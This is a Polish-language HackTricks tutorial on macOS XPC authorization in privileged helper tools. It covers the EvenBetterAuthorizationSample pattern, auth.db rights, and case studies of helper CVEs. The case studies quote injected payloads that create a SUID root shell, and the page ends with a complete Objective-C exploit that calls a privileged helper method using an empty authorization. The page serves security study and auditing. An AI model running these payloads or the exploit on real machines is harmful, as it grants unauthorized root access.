# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>Autoryzacja XPC w macOS

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>Autoryzacja XPC

Apple oferuje również inny sposób sprawdzenia, czy łączący się proces ma **uprawnienia do wywołania udostępnionej metody XPC**.<sup>[[2]](#references)</sup>

Gdy aplikacja musi **wykonywać działania jako uprzywilejowany użytkownik**, zamiast uruchamiać aplikację jako uprzywilejowany użytkownik, zwykle instaluje jako root narzędzie HelperTool w postaci usługi XPC, którą aplikacja może wywołać, aby wykonać te działania. Aplikacja wywołująca usługę powinna jednak mieć odpowiednie uprawnienia.

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnection zawsze zwraca YES

Przykład można znaleźć w [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample). W pliku `App/AppDelegate.m` aplikacja próbuje **połączyć się** z **HelperTool**. Natomiast w pliku `HelperTool/HelperTool.m` funkcja **`shouldAcceptNewConnection`** **nie sprawdza** żadnego z wcześniej wymienionych wymagań. Zawsze zwraca YES:<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

Więcej informacji o prawidłowym konfigurowaniu tego sprawdzenia:


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>Uprawnienia aplikacji

Jednak **wywołanie metody narzędzia HelperTool wiąże się z autoryzacją**.

Funkcja **`applicationDidFinishLaunching`** z pliku `App/AppDelegate.m` po uruchomieniu aplikacji utworzy pusty obiekt odwołania do autoryzacji. To powinno zawsze działać.\
Następnie spróbuje **dodać pewne uprawnienia** do tego obiektu, wywołując `setupAuthorizationRights`:

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

Funkcja `setupAuthorizationRights` z pliku `Common/Common.m` zapisuje uprawnienia aplikacji w bazie autoryzacji `/var/db/auth.db`. Zwróć uwagę, że dodaje tylko te uprawnienia, których nie ma jeszcze w bazie:

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

Funkcja `enumerateRightsUsingBlock` służy do pobierania uprawnień aplikacji zdefiniowanych w `commandInfo`:

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

Oznacza to, że po zakończeniu tego procesu uprawnienia zadeklarowane w `commandInfo` zostaną zapisane w `/var/db/auth.db`. Dla **każdej metody** , która **wymaga uwierzytelnienia**, baza danych zawiera **nazwę uprawnienia** oraz **`kCommandKeyAuthRightDefault`**. Ta ostatnia wartość **wskazuje, kto może uzyskać to uprawnienie**.<sup>[[1]](#references)</sup>

Istnieją różne zakresy określające, kto może uzyskać dostęp do danego uprawnienia. Niektóre z nich są zdefiniowane w [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h) (możesz znaleźć [je wszystkie tutaj](https://www.dssw.co.uk/reference/authorization-rights/)), ale w skrócie:<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">Nazwa</th><th width="165">Wartość</th><th>Opis</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>Każdy</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>Nikt</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>Bieżący użytkownik musi być administratorem (należeć do grupy administratorów)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>Poproś użytkownika o uwierzytelnienie.</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>Poproś użytkownika o uwierzytelnienie. Musi być administratorem (należeć do grupy administratorów).</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>Określ reguły</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>Podaj dodatkowe komentarze po prawej stronie</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>Weryfikacja uprawnień

W pliku `HelperTool/HelperTool.m` funkcja **`readLicenseKeyAuthorization`** sprawdza, czy wywołujący jest uprawniony do **wykonania danej metody** , wywołując funkcję **`checkAuthorization`**. Ta funkcja sprawdzi, czy **authData** przesłane przez wywołujący proces ma **prawidłowy format** , a następnie sprawdzi, **co jest potrzebne do uzyskania uprawnienia** do wywołania konkretnej metody. Jeśli wszystko pójdzie dobrze, **zwrócony `error` będzie miał wartość `nil`**:

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

Aby **sprawdzić wymagania dotyczące uzyskania uprawnienia** do wywołania tej metody, `authorizationRightForCommand` sprawdza wspomniany wcześniej obiekt **`commandInfo`** . Następnie wywołuje **`AuthorizationCopyRights`** , aby sprawdzić, **czy wywołujący ma uprawnienia** do wywołania funkcji (zwróć uwagę, że flagi pozwalają na interakcję z użytkownikiem).<sup>[[1]](#references)[[3]](#references)</sup>

W tym przypadku, aby wywołać funkcję `readLicenseKeyAuthorization`, wartość `kCommandKeyAuthRightDefault` jest ustawiona na `@kAuthorizationRuleClassAllow`. Zatem **każdy może ją wywołać**.

### <span class="translation-source-anchor" id="db-information"></span>Informacje o bazie danych

Jak wspomniano, te informacje są przechowywane w `/var/db/auth.db`. Wszystkie zapisane reguły można wyświetlić za pomocą:

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

Następnie można sprawdzić, kto ma dostęp do danego uprawnienia, używając:

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>Uprawnienia o zbyt szerokim zakresie

[**Tutaj**](https://www.dssw.co.uk/reference/authorization-rights/) znajdziesz **wszystkie konfiguracje uprawnień** , ale kombinacje niewymagające interakcji z użytkownikiem to:<sup>[[10]](#references)</sup>

1. **'authenticate-user': 'fałsz'**
   - To najbardziej bezpośredni klucz. Ustawienie go na `false` oznacza, że użytkownik nie musi się uwierzytelniać, aby uzyskać to uprawnienie.
   - Używa się go **w połączeniu z jednym z dwóch poniższych kluczy lub ze wskazaniem grupy** , do której użytkownik musi należeć.
2. **'zezwól-root': 'prawda'**
   - Jeśli użytkownik działa jako root (co oznacza podwyższone uprawnienia), a ten klucz ma wartość `true`, root może potencjalnie uzyskać to uprawnienie bez dodatkowego uwierzytelniania. Zazwyczaj jednak uzyskanie statusu roota i tak wymaga uwierzytelnienia, więc dla większości użytkowników nie oznacza to scenariusza „bez uwierzytelniania”.
3. **'właściciel-sesji': 'prawda'**
   - Jeśli ustawiono wartość `true`, właściciel sesji (aktualnie zalogowany użytkownik) automatycznie uzyska to uprawnienie. Może to ominąć dodatkowe uwierzytelnianie, jeśli użytkownik jest już zalogowany.
4. **'shared': 'true'**
   - Ten klucz nie przyznaje uprawnień bez uwierzytelniania. Jeśli ma wartość `true`, oznacza to, że po uwierzytelnieniu uprawnienie może być współdzielone przez wiele procesów, bez konieczności ponownego uwierzytelniania każdego z nich. Jednak pierwsze przyznanie uprawnienia nadal wymaga uwierzytelniania, chyba że zostanie połączone z innymi kluczami, takimi jak `'authenticate-user': 'false'`.

Możesz [**użyć tego skryptu**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9), aby znaleźć interesujące uprawnienia:

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>Analizy przypadków obejścia autoryzacji

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool**: Uprzywilejowana usługa Mach `com.acustica.HelperTool` akceptuje każde połączenie, a jej procedura `checkAuthorization:` wywołuje `AuthorizationCopyRights(NULL, …)`, więc każda 32-bajtowa wartość przechodzi weryfikację. Następnie `executeCommand:authorization:withReply:` przekazuje kontrolowane przez atakującego ciągi rozdzielone przecinkami do `NSTask` z uprawnieniami roota, co umożliwia użycie takich ładunków jak:

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

łatwo utworzyć powłokę SUID roota. Szczegóły w [tym opisie](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/).<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – InstallationHelper Plugin Alliance**: Odbiornik zawsze zwraca YES, a ten sam wzorzec z NULL i `AuthorizationCopyRights` pojawia się w `checkAuthorization:`. Metoda `exchangeAppWithReply:` dwukrotnie konkatenkuje dane wejściowe atakującego z ciągiem `system()`, więc wstrzyknięcie metaznaków powłoki do `appPath` (np. `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) umożliwia wykonanie kodu jako root za pośrednictwem usługi Mach `com.plugin-alliance.pa-installationhelper`. Więcej informacji [tutaj](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/).<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – pomocnik Jamf Compliance Editor**: Uruchomienie audytu tworzy `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist`, udostępnia usługę Mach `com.jamf.complianceeditor.helper`, i udostępnia metodę `-executeScriptAt:arguments:then:` bez weryfikacji `AuthorizationExternalForm` ani podpisu kodu wywołującego. Prosty exploit tworzy pusty obiekt referencyjny za pomocą `AuthorizationCreate`, łączy się przez `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]` i wywołuje metodę, aby uruchomić dowolne pliki binarne jako root. Pełne notatki z analizy wstecznej (wraz z PoC) znajdują się w [opisie Mykoli Grymalyuka](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html).<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – pomocnik FortiClient Mac**: FortiClient Mac w wersjach 7.0.0–7.0.14, 7.2.0–7.2.8 i 7.4.0–7.4.2 akceptował spreparowane komunikaty XPC, które trafiały do uprzywilejowanego pomocnika pozbawionego mechanizmów kontroli autoryzacji. Ponieważ pomocnik ufał własnemu, uprzywilejowanemu `AuthorizationRef`, każdy użytkownik lokalny mogący wysyłać wiadomości do usługi mógł skłonić ją do wykonania dowolnych zmian konfiguracji lub poleceń jako root. Szczegóły w [podsumowaniu komunikatu SentinelOne](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>Wskazówki dotyczące szybkiej analizy wstępnej

- Gdy aplikacja zawiera zarówno interfejs graficzny, jak i pomocnika, porównaj ich wymagania dotyczące kodu i sprawdź, czy `shouldAcceptNewConnection` zabezpiecza odbiornik za pomocą `-setCodeSigningRequirement:` (lub weryfikuje `SecCodeCopySigningInformation`). Brak kontroli zwykle prowadzi do przypadków CWE-863, takich jak ten dotyczący Jamf. Szybki podgląd wygląda tak:

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- Porównaj, co pomocnik *uważa* , że autoryzuje, z tym, co przekazuje klient. Podczas analizy wstecznej ustaw punkt przerwania na `AuthorizationCopyRights` i potwierdź, że `AuthorizationRef` pochodzi z `AuthorizationCreateFromExternalForm` (dostarczonego przez klienta), a nie z własnego uprzywilejowanego kontekstu pomocnika; w przeciwnym razie prawdopodobnie znaleziono wzorzec CWE-863 podobny do opisanych powyżej przypadków.

## <span class="translation-source-anchor" id="reversing-authorization"></span>Analiza wsteczna autoryzacji

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>Sprawdzanie, czy używany jest EvenBetterAuthorization

Jeśli znajdziesz funkcję: **`[HelperTool checkAuthorization:command:]`** , to prawdopodobnie proces używa wspomnianego wcześniej schematu autoryzacji:

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

Jeśli ta funkcja wywołuje takie interfejsy API jak `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights` i `AuthorizationFree`, używa wzorca [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154).

Sprawdź **`/var/db/auth.db`** , aby ustalić, czy można uzyskać uprawnienia do wywołania jakiejś uprzywilejowanej operacji bez udziału użytkownika.

### <span class="translation-source-anchor" id="protocol-communication"></span>Komunikacja protokołu

Następnie musisz znaleźć schemat protokołu, aby móc nawiązać komunikację z usługą XPC.

Funkcja **`shouldAcceptNewConnection`** wskazuje eksportowany protokół:

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

W tym przypadku mamy to samo co w EvenBetterAuthorizationSample — [**sprawdź tę linię**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94).

Znając nazwę używanego protokołu, można **zrzucić jego definicję nagłówka** za pomocą:

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

Na koniec musimy tylko poznać **nazwę udostępnionej usługi Mach** , aby nawiązać z nią komunikację. Można to ustalić na kilka sposobów:

- W metodzie **`[HelperTool init]`** , w której widać używaną usługę Mach:

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- W pliku plist launchd:

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>Przykład exploita

W tym przykładzie utworzono:

- Definicję protokołu z funkcjami
- Puste uwierzytelnienie, które posłuży do zażądania dostępu
- Połączenie z usługą XPC
- Wywołanie funkcji, jeśli połączenie się powiodło

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>Inne nadużywane narzędzia pomocnicze XPC do uzyskiwania uprawnień

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Apple Developer — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([kopia lustrzana w serwisie GitHub](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Apple Developer — usługi autoryzacji](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Apple Developer — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395: eskalacja uprawnień w Jamf Compliance Editor](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251: luka umożliwiająca eskalację uprawnień w FortiClient Mac](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – lokalna eskalacja uprawnień przez usługę XPC Acustica Audio HelperTool w Aquarius Desktop na macOS](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – lokalna eskalacja uprawnień przez usługę XPC InstallationHelper w Plugin Alliance](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805: eskalacja uprawnień w platformie Apple EndpointSecurity (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Otwarte oprogramowanie Apple — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [Dokumentacja praw autoryzacji (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
